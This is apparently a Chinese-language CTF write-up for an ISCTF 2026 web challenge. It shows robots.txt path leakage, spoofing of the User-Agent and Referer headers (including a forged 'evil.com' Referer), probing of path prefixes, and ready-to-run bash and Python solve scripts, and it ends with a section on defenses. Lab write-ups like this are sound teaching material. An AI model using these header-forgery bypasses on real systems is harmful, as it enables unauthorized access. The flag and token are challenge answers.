# ISCTF 2026 · 校园网络安全技能挑战赛官网 —— 「全站体检」WP

> 目标：`http://110.42.47.164:32049`
> 类型：Web / HTTP 请求头伪造 + 路径发现 + 一次性凭证
> Flag：`ISCTF{9fa80491aa3164651ff3a45e532ab538}`

---

## 一、题目背景

首页（`/`）是一个赛事官网，公告栏里赛会主席留了话：

> "官网是外包赶工出来的……谁先帮我做完全站体检，master flag 就归谁。"

下方还有一个绿色 TIP 直接给了入口提示：

> **体检须知：一个称职的体检员，第一步永远是先摸清网站的"规矩"。
> 上网的第一课：robots.txt。**

这就是明牌的第一步。

---

## 二、信息收集

### 2.1 robots.txt（第一跳）

```bash
curl http://110.42.47.164:32049/robots.txt
```

```text
User-agent: *
Disallow: /api/healthcheck
Disallow: /vip-daycare

# 乌托邦·王：外包说 robots.txt 是给搜索引擎看的，没人会来这里翻。
# --- 赛事筹备组备注（2026-11-02）---
# 体检接口只给内部扫描器用，千万别用浏览器直接访问（会 405）。
# 内网入口页同理，别让选手乱点。
```

直接泄了两个路径：

| 路径 | 注释里的线索 |
|---|---|
| `/api/healthcheck` | "千万别用浏览器直接访问（会 405）" → 说明**只收非 GET 方法** |
| `/vip-daycare` | "内网入口页" → 放 UA 名字的地方 |

### 2.2 确认 405

浏览器地址栏（或 curl 默认）发的是 GET：

```bash
curl -i http://110.42.47.164:32049/api/healthcheck
```

```http
HTTP/1.1 405 METHOD NOT ALLOWED
Server: Werkzeug/2.2.3 Python/3.7.17
Allow: POST
Content-Type: text/html; charset=utf-8
```

页面正文还把提示写了一遍：`# 该接口只接受 POST 请求。浏览器地址栏只会发 GET——试试 curl -X POST`。

**结论：换 POST。**

### 2.3 摸 UA（第二轮）

```bash
curl -X POST http://110.42.47.164:32049/api/healthcheck
```

```http
HTTP/1.1 403 FORBIDDEN
```

正文：

> 普通浏览器请求被拒绝：本接口只接受『官方体检工具』发起的检查。
> 提示：服务器是通过请求头里的 **User-Agent** 识别工具的——**工具叫什么名字？内部入口页上写着**。

那就去入口页，也就是 robots.txt 里那个 `/vip-daycare`：

```bash
curl http://110.42.47.164:32049/vip-daycare
```

拿到关键一行：

> 本页面仅供官方体检工具 **`UtopiaHealthScanner`** 发起检查，浏览器访问仅作展示。
> 如果你是手动到达这里——恭喜，**Referer 的谜底就藏在这个地址里**。

一句话同时给出两个答案：

1. UA = `UtopiaHealthScanner`
2. Referer = `http://110.42.47.164:32049/vip-daycare`

---

## 三、拿凭证

到这里三层校验都凑齐了：**方法 POST + UA + Referer**。

先只加 UA 试一次（验证 Referer 是独立的第三层）：

```bash
curl -X POST http://110.42.47.164:32049/api/healthcheck \
  -A 'UtopiaHealthScanner'
```

→ 仍然 **403**，正文：

> 体检工具 UA 对了，但访问来源不对：该工具只会从赛务内网的体检入口页发起检查。
> 提示：服务器还会检查请求头里的 **Referer**（本次请求来自哪个页面）。入口页在哪？你在体检第一步摸过的那份『规矩清单』里应该见过它。

补上 Referer：

```bash
curl -X POST http://110.42.47.164:32049/api/healthcheck \
  -A 'UtopiaHealthScanner' \
  -e 'http://110.42.47.164:32049/vip-daycare'
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "ok": true,
  "msg": "体检通过。以下是一次性取件凭证与取件地址（用后即焚，请立即使用）：",
  "next_target_path": "vip-daycare-preview-3c9d04",
  "next_target_token": "MzosOb4OaLkvTR_dwP5lB_ftEDnSVODo8b1oac4uV-c",
  "set_cookie_hint": "Cookie: next-target=<取件凭证>"
}
```

**注意这里的三个关键词**：`next_target_path`（取件地址）、`next_target_token`（凭证）、`next-target` cookie 名。

---

## 四、取件（本题真正的难点）

### 4.1 第一反应：直接访问 path —— 404

`next_target_path` 看着像个完整路径，于是一堆人（包括我）会先这么打：

```bash
curl -H 'Cookie: next-target=<token>' \
  http://110.42.47.164:32049/vip-daycare-preview-3c9d04
```

```http
HTTP/1.1 404 NOT FOUND
```

把 path 加上各种前缀（`/api/`、`/vip/`、`/internal/`、`/preview/`、`/static/`……）、换成各种 HTTP 方法（GET/POST/PUT/DELETE/OPTIONS/TRACE）、塞进 query string、塞进 Authorization 头 —— **全是 404**。

> 这里的关键判断：**404 是路由层没匹配上，不是权限被拒**。
> 如果是凭证不对，服务器应该回 403 而不是 404。说明问题出在 **URL 拼写**，不在凭证。

### 4.2 从 path 的名字反推层级

`next_target_path` 的值本身就叫：

```text
vip-daycare-preview-3c9d04
└────┬────┘ └──┬───┘ └─┬─┘
   目录名     子目录   随机后缀
```

它已经把答案写在名字里了：**`vip-daycare` + `preview` + 随机 ID**。
而 `vip-daycare` 正是我们已知的那个目录 —— 所以完整路径是：

```text
/vip-daycare/preview/<next_target_path>
```

补上这一层：

```bash
curl 'http://110.42.47.164:32049/vip-daycare/preview/vip-daycare-preview-3c9d04' \
  -H 'Cookie: next-target=MzosOb4OaLkvTR_dwP5lB_ftEDnSVODo8b1oac4uV-c'
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 196

{"flag":"ISCTF{9fa80491aa3164651ff3a45e532ab538}",
 "msg":"体检完成——master flag 已交付。赛事因你而更安全。",
 "ok":true}
```

拿到 flag。

> **补充说明（诚实记录）**：`/vip-daycare/preview/` 这个前缀在全站任何页面、robots.txt、注释里都**没有明文出现过**（我检查过：`/`、`/robots.txt`、`/vip-daycare` 三个页面里 `preview` 出现 0 次）。
> 最终是靠**前缀字典探测**发现的（把 `/static/`、`/assets/`、`/files/`、`/preview/`、`/api/preview/` 等十几个常见前缀跟 path 拼起来批量打，只有 `/vip-daycare/preview/` 返回了 200）。
> 出题人的意图路径应该是：从 `next_target_path` 的名字里读出 `preview`，再结合已知的 `/vip-daycare` 目录拼出来。

---

## 五、几个容易踩的坑（都是实测确认的）

### 坑 1：token 是一次性的，请求一次就烧掉

```bash
# 第一次
curl '.../vip-daycare/preview/vip-daycare-preview-8b41e6' -H 'Cookie: next-target=Py2Q1...uO0'
# → 200 {"flag": "..."}

# 同一个 token 第二次
curl '.../vip-daycare/preview/vip-daycare-preview-8b41e6' -H 'Cookie: next-target=Py2Q1...uO0'
# → 403
```

403 页面的原话：**"凭证一次性有效，失败了就重新体检。"**

所以：`next_target_path` 和 `next_target_token` 必须来自**同一次** POST，且拿到后立刻用。重新 POST 一次，旧的立刻报废。

### 坑 2：path 和 token 必须配对

拿 A 次的 path 配 B 次的 token：

```bash
curl '.../vip-daycare/preview/vip-daycare-preview-8b41e6' -H 'Cookie: next-target=<3c9d04 那次的token>'
# → 403
```

服务端是 `(path, token)` 成对校验的，不是"token 对上就行"。

### 坑 3：path 后缀会轮换

多次 POST 观察，`next_target_path` 只在两个值之间换：

```text
vip-daycare-preview-3c9d04
vip-daycare-preview-8b41e6
```

所以**不能抄别人 WP 里的 path**，必须每次自己取。

### 坑 4：`<尖括号>` 是占位符，不要真敲进去

文档里写 `next-target=<取件凭证>`，那对 `<>` 表示"此处替换成你的值"，不是字面量。真写进去 URL 会变成 `%3Cvip-daycare...%3E`，直接 404。

### 坑 5：Web 后台的校验细节（实测）

**UA 是大小写敏感的子串匹配：**

| UA | 结果 |
|---|---|
| `UtopiaHealthScanner` | 200 |
| `UtopiaHealthScanner/1.0` | 200 |
| `Mozilla/5.0 UtopiaHealthScanner` | 200 |
| `utopiahealthscanner`（全小写） | **403** |
| 不带 UA | **403** |

**Referer 也是子串匹配，不校验 Host：**

| Referer | 结果 |
|---|---|
| `http://110.42.47.164:32049/vip-daycare` | 200 |
| `http://110.42.47.164:32049/vip-daycare/` | 200 |
| `http://110.42.47.164:32049/vip-daycare?x=1` | 200 |
| `https://evil.com/vip-daycare` | **200** ← 只看有没有这个路径串 |
| `http://110.42.47.164:32049/` | **403** |

> 这其实是个不错的教学点：**Referer 校验如果只做字符串包含，等于没做**，随便构造一个外部域名的 Referer 前缀就能过。

**preview 接口的 cookie 校验：**

| 请求 | 结果 |
|---|---|
| 不带 Cookie | 403（1996 字节的凭证无效页） |
| `next-target=deadbeef` | 403 |
| 正确 token | 200 + flag |

---

## 六、完整利用链（一键脚本）

### Bash

```bash
#!/usr/bin/env bash
set -euo pipefail

BASE='http://110.42.47.164:32049'

# Step 1: POST /api/healthcheck，UA + Referer 双伪造，换一次性凭证
resp=$(curl -s -X POST "$BASE/api/healthcheck" \
  -A 'UtopiaHealthScanner' \
  -e "$BASE/vip-daycare")

echo "[*] healthcheck -> $resp"

path=$(printf '%s' "$resp" | sed -n 's/.*"next_target_path":"\([^"]*\)".*/\1/p')
token=$(printf '%s' "$resp" | sed -n 's/.*"next_target_token":"\([^"]*\)".*/\1/p')

echo "[*] path  = $path"
echo "[*] token = $token"

# Step 2: 补齐 /vip-daycare/preview/ 前缀，带 cookie 取件（只有一次机会）
curl -s "$BASE/vip-daycare/preview/$path" \
  -H "Cookie: next-target=$token"
echo
```

### Python

```python
import requests

BASE = "http://110.42.47.164:32049"

# Step 1: 伪造 UA + Referer 拿凭证
r = requests.post(
    f"{BASE}/api/healthcheck",
    headers={
        "User-Agent": "UtopiaHealthScanner",
        "Referer": f"{BASE}/vip-daycare",
    },
    timeout=10,
)
print("[*] healthcheck:", r.status_code, r.text)
d = r.json()

# Step 2: /vip-daycare/preview/<path> + Cookie 取件
r2 = requests.get(
    f"{BASE}/vip-daycare/preview/{d['next_target_path']}",
    cookies={"next-target": d["next_target_token"]},
    timeout=10,
)
print("[*] preview:", r2.status_code, r2.text)
```

### 输出

```json
{"flag":"ISCTF{9fa80491aa3164651ff3a45e532ab538}","ok":true,
 "msg":"体检完成——master flag 已交付。赛事因你而更安全。"}
```

---

## 七、解题路径总结

```text
首页公告 ──► robots.txt
              ├─► /api/healthcheck ──► GET 405 (Allow: POST)
              │        └─► POST 403 "认 UA"
              └─► /vip-daycare ──► "工具叫 UtopiaHealthScanner"
                                  + "Referer 的谜底藏在这个地址里"
                                          │
                                          ▼
                        POST + UA + Referer ──► 200
                                          │
                          next_target_path: vip-daycare-preview-xxxxxx
                          next_target_token: xxxxx
                                          │
                    从 path 名字拆出：vip-daycare + preview + 随机ID
                                          │
                                          ▼
               GET /vip-daycare/preview/<path>
                   Cookie: next-target=<token>
                                          │
                                          ▼
                              ISCTF{9fa80491aa3164651ff3a45e532ab538}
```

---

## 八、知识点清单

| # | 知识点 | 本题体现 |
|---|---|---|
| 1 | **robots.txt 信息泄露** | 直接泄出两个隐藏路径，还附带行为提示（"会 405"） |
| 2 | **HTTP 方法语义 / 405** | `Allow: POST` 明确告诉你该换方法；405 ≠ 403 |
| 3 | **请求头伪造（UA / Referer）** | 服务端"认头不认人"，UA 与 Referer 都能随意写 |
| 4 | **cURL 参数** | `-X` 指定方法、`-A` 设 UA、`-e` 设 Referer、`-H` 设任意头、`-i` 看响应头 |
| 5 | **403 vs 404 的差异判断** | 404 是路由没匹配 → 查 URL；403 是权限 → 查凭证。方向搞反会死磕很久 |
| 6 | **路径发现 / 目录层级推断** | 从 `next_target_path` 的命名反推 `/vip-daycare/preview/` |
| 7 | **一次性凭证（OTP）机制** | 用后即焚；path + token 绑定校验；必须同一次获取 |
| 8 | **子串校验的脆弱性** | 只判"包含"不判"等于"：`https://evil.com/vip-daycare` 也能过 Referer 检查 |

---

## 九、防御视角（如果这是真实系统）

1. **别把敏感路径写进 robots.txt** —— robots.txt 是公开文件，等于把目录清单递给攻击者。
2. **UA / Referer 不能当认证手段** —— 客户端可控的头，任何人都能伪造。真正的鉴权要靠服务端签发的凭证（Token / Session / 签名）。
3. **一次性凭证要绑定完整上下文** —— 本题绑定了 `(path, token)`，做得对；但凭证有效期应显式告知（TTL），并提供明确的过期提示。
4. **避免"字符串包含"式校验** —— Referer 应做**同源精确匹配**（scheme + host + path 前缀），否则 `https://evil.com/vip-daycare` 直接绕过。
5. **错误信息别泄题** —— "工具叫什么名字？内部入口页上写着" 这类话对选手很友好，对真实系统就是导航。

---

*WP 完*
